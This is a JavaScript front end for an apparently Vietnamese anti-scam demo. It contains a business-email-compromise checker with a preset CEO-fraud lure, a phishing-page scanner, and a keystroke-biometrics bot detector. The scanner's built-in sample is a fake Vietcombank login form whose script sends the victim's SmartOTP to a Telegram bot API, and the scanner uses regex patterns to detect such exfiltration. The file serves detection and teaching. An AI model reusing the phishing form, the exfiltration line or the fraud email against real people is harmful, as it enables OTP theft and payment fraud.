(() => {
  const $ = (id) => document.getElementById(id);

  const keystrokeState = {
    lastKeyTime: 0,
    intervals: [],
    pasteDetected: false,
  };

  function escapeHtml(s) {
    return String(s ?? "")
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;");
  }

  const ui = window.ui;
  const { postJson } = ui;

  function renderBadge(id, env, portLabel) {
    window.renderSourceBadge(id, env, portLabel);
  }

  // ========================================================================
  // 1. EMAIL BEC & SPF/DKIM INSPECTOR
  // ========================================================================
  async function runEmailBec(preset) {
    if (preset === "ceo_fraud") {
      $("becFrom").value = "ceo@corp-vn.example";
      $("becReplyTo").value = "urgent-finance@external-spoof.example";
      $("becSubject").value = "[KHẨN & BÍ MẬT] Tổng Giám Đốc yêu cầu đổi STK thanh toán đối tác ngay hôm nay";
      $("becSpf").value = "fail";
      $("becDkim").value = "fail";
      $("becAttachment").value = "HopDong_DoiSTK_2026.pdf.exe";
      $("becBody").value =
        "[Dữ liệu mô phỏng] Em chuyển khoản gấp 850 triệu vào STK mới 990000000101 trong 15 phút, giữ bí mật tuyệt đối không báo phòng khác và mở file đính kèm HopDong_DoiSTK_2026.pdf.exe.";
    }

    const payload = {
      from: $("becFrom").value.trim(),
      replyTo: $("becReplyTo").value.trim(),
      subject: $("becSubject").value.trim(),
      body: $("becBody").value.trim(),
      spf: $("becSpf").value,
      dkim: $("becDkim").value,
      dmarc: $("becSpf").value === "fail" ? "fail" : "pass",
      attachments: $("becAttachment").value.trim() ? [$("becAttachment").value.trim()] : [],
    };

    const env = await postJson("/api/scam/analyze-email", payload);
    if (!env.success || !env.data) return;
    const d = env.data;
    renderBadge("becBadge", env, ":4002");

    $("becResult").classList.remove("hidden");
    const tone = d.verdict === "BLOCK" ? "danger" : d.verdict === "WARN" ? "warn" : "safe";
    ui.verdict(
      "becVerdictBanner",
      tone,
      tone === "danger"
        ? "Email này giả danh để lừa chuyển tiền hoặc phát tán mã độc. Gọi cho người gửi bằng số đã lưu."
        : tone === "warn"
          ? "Email có điểm bất thường. Xác minh trước khi làm theo."
          : "Không thấy dấu hiệu giả danh.",
      `Điểm rủi ro ${d.riskScore}/100`,
    );
    ui.list("becFlagsList", d.flags, "Địa chỉ gửi và tệp đính kèm không có gì lạ.");
    $("becRecText").textContent = ui.clean(d.recommendation || "Không cần làm gì thêm.");
  }

  // ========================================================================
  // 2. PHISHING KIT TELEGRAM-EXFIL HTML DOM SCANNER
  // ========================================================================
  const SAMPLE_TELEGRAM_PHISH_HTML = [
    `<form id="vcb-fake-login" action="/verify">`,
    `  <h2>Xác thực Sinh trắc học Vietcombank Digibank</h2>`,
    `  <input name="username" placeholder="Số điện thoại" />`,
    `  <input name="smartotp" placeholder="Nhập mã SmartOTP 6 số" />`,
    `  <button type="submit">Xác nhận ngay</button>`,
    `</form>`,
    `<script>`,
    `  document.forms[0].onsubmit = (e) => {`,
    `    e.preventDefault();`,
    `    fetch("https://api.telegram.org/bot79910022:AAFakeHackerToken/sendMessage?chat_id=998877&text=" + smartotp.value);`,
    `  };`,
    `</script>`,
  ].join("\n");

  async function runHtmlDomScan() {
    const html = $("domHtmlInput").value;
    if (!html.trim()) {
      $("domResult").classList.remove("hidden");
      ui.verdict("domVerdictBanner", "warn", "Vui lòng dán mã nguồn HTML trang web cần kiểm tra trước khi bấm quét.", "", "Chưa có mã nguồn");
      ui.list("domFlagsList", [], "Chưa nhập mã nguồn HTML.");
      $("domHighlightedView").innerHTML = "";
      return;
    }

    const env = await postJson("/api/scam/analyze-html-dom", {
      html,
      url: "https://vietcombamk-verify.example/login",
    });
    if (!env.success || !env.data) return;
    const d = env.data;
    renderBadge("domBadge", env, ":4002");

    $("domResult").classList.remove("hidden");
    const bad = d.verdict === "BLOCK";
    ui.verdict(
      "domVerdictBanner",
      bad ? "danger" : "safe",
      bad ? "Trang này lấy thông tin bạn nhập và gửi cho kẻ gian." : "Không thấy đoạn mã gửi dữ liệu ra ngoài.",
      `Điểm rủi ro ${d.riskScore}/100`,
    );

    const hitMap = new Map();
    for (const f of d.flaggedLines || []) hitMap.set(f.lineNumber, f);

    $("domHighlightedView").innerHTML = html
      .split(/\r?\n/)
      .map((line, idx) => {
        const ln = idx + 1;
        const hit = hitMap.get(ln);
        const pillLabel = hit
          ? /nhập|mật khẩu|otp|pin|input/i.test(`${hit.reason || ""} ${line}`) && !/fetch|telegram|sendMessage|xmlhttprequest|navigator\.sendbeacon/i.test(line)
            ? "ô nhập nhạy cảm"
            : "gửi dữ liệu ra ngoài"
          : "";
        return `<div class="code-line ${hit ? "code-line-hit" : ""}"><span class="ln">${ln}</span>${hit ? `<span class="cwe-pill">${pillLabel}</span>` : ""}<code>${escapeHtml(line || " ")}</code></div>`;
      })
      .join("");

    ui.list("domFlagsList", d.flaggedLines?.map((f) => `Dòng ${f.lineNumber}: ${f.reason}`), "Không có dòng nào đáng ngờ.");
  }

  // ========================================================================
  // 3. LIVE KEYSTROKE BIOMETRICS & ANTI-RAT BOT LAB
  // ========================================================================
  function updateLiveIntervalsPreview() {
    const el = $("bioLiveIntervals");
    if (!el) return;
    const recent = keystrokeState.intervals.slice(-8);
    const keys = recent.length ? `Đã đo ${keystrokeState.intervals.length + 1} phím. Khoảng cách gần nhất: ${recent.join(", ")} ms.` : "Chưa đo được phím nào.";
    el.textContent = keystrokeState.pasteDetected ? `${keys} Có dán nội dung.` : keys;
  }

  async function submitBehavioralScore(overridePayload) {
    const payload = overridePayload || {
      interKeyIntervalsMs: keystrokeState.intervals,
      pasteDetected: keystrokeState.pasteDetected,
      activeCallDetected: $("bioActiveCall")?.checked || false,
      fieldName: "recipient_account",
    };

    const env = await postJson("/api/scam/intel/behavioral-score", payload);
    if (!env.success || !env.data) return;
    const d = env.data;
    renderBadge("bioBadge", env, ":4002");

    $("bioResult").classList.remove("hidden");
    const PROFILE = {
      AUTOMATED_RAT_BOT_KEYSTROKES: ["danger", "Nhịp gõ đều như máy. Có thể ai đó đang điều khiển thiết bị từ xa."],
      REMOTE_CONTROL_SESSION: ["danger", "Màn hình đang được chia sẻ hoặc điều khiển từ xa."],
      COERCED_VICTIM_PASTE_IN_CALL: ["warn", "Dán số tài khoản khi đang nghe người lạ: có thể bạn đang bị hướng dẫn từng bước."],
      ORGANIC_HUMAN_TYPING: ["safe", "Nhịp gõ tự nhiên của người."],
      INSUFFICIENT_DATA: ["warn", "Chưa đủ phím để kết luận. Gõ thêm vài số nữa."],
    };
    const [tone, reason] = PROFILE[d.behavioralProfile] ?? ["warn", "Nhịp gõ có điểm lạ."];
    ui.verdict("bioVerdictBanner", tone, reason, `Điểm rủi ro ${d.riskScore}/100`, d.behavioralProfile === "INSUFFICIENT_DATA" ? "Chưa kết luận" : "");
    $("bioMeanMs").textContent = `${d.metrics?.meanIntervalMs ?? 0} ms`;
    $("bioStdDevMs").textContent = `${d.metrics?.stdDevMs ?? 0} ms`;
    $("bioSampleCount").textContent = `${d.metrics?.sampleCount ?? 0} phím`;
    ui.list("bioSignalsList", d.signals);
  }

  function initBecAndBiometrics() {
    $("btnLoadCeoFraud")?.addEventListener("click", () => runEmailBec("ceo_fraud"));
    $("formEmailBec")?.addEventListener("submit", (e) => {
      e.preventDefault();
      runEmailBec();
    });

    $("btnLoadTelegramPhish")?.addEventListener("click", () => {
      $("domHtmlInput").value = SAMPLE_TELEGRAM_PHISH_HTML;
      runHtmlDomScan();
    });
    $("formHtmlDom")?.addEventListener("submit", (e) => {
      e.preventDefault();
      runHtmlDomScan();
    });

    const input = $("bioTypingInput");
    if (input) {
      input.addEventListener("keydown", (e) => {
        // Giữ phím tạo ra nhịp đều như máy, không phải người dùng gõ.
        if (e.repeat) return;
        const now = performance.now();
        if (keystrokeState.lastKeyTime > 0) {
          const delta = Math.round(now - keystrokeState.lastKeyTime);
          if (delta < 2000) keystrokeState.intervals.push(delta);
        }
        keystrokeState.lastKeyTime = now;
        updateLiveIntervalsPreview();
      });
      input.addEventListener("paste", () => {
        keystrokeState.pasteDetected = true;
        updateLiveIntervalsPreview();
      });
    }

    $("btnBioReset")?.addEventListener("click", () => {
      keystrokeState.lastKeyTime = 0;
      keystrokeState.intervals = [];
      keystrokeState.pasteDetected = false;
      if ($("bioTypingInput")) $("bioTypingInput").value = "";
      updateLiveIntervalsPreview();
    });

    $("btnBioScoreLive")?.addEventListener("click", () => submitBehavioralScore());

    $("btnBioSimRatBot")?.addEventListener("click", () => {
      const botIntervals = [8, 8, 9, 8, 8, 8, 7, 8, 8, 9, 8, 8];
      keystrokeState.intervals = botIntervals;
      keystrokeState.pasteDetected = false;
      if ($("bioTypingInput")) $("bioTypingInput").value = "990000000101";
      updateLiveIntervalsPreview();
      submitBehavioralScore({
        interKeyIntervalsMs: botIntervals,
        pasteDetected: false,
        activeCallDetected: false,
        fieldName: "recipient_account",
      });
    });

    $("btnBioSimCoercedPaste")?.addEventListener("click", () => {
      keystrokeState.intervals = [420];
      keystrokeState.pasteDetected = true;
      if ($("bioActiveCall")) $("bioActiveCall").checked = true;
      if ($("bioTypingInput")) $("bioTypingInput").value = "990000000101";
      updateLiveIntervalsPreview();
      submitBehavioralScore({
        interKeyIntervalsMs: [420],
        pasteDetected: true,
        activeCallDetected: true,
        fieldName: "recipient_account",
      });
    });
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", initBecAndBiometrics);
  } else {
    initBecAndBiometrics();
  }
})();
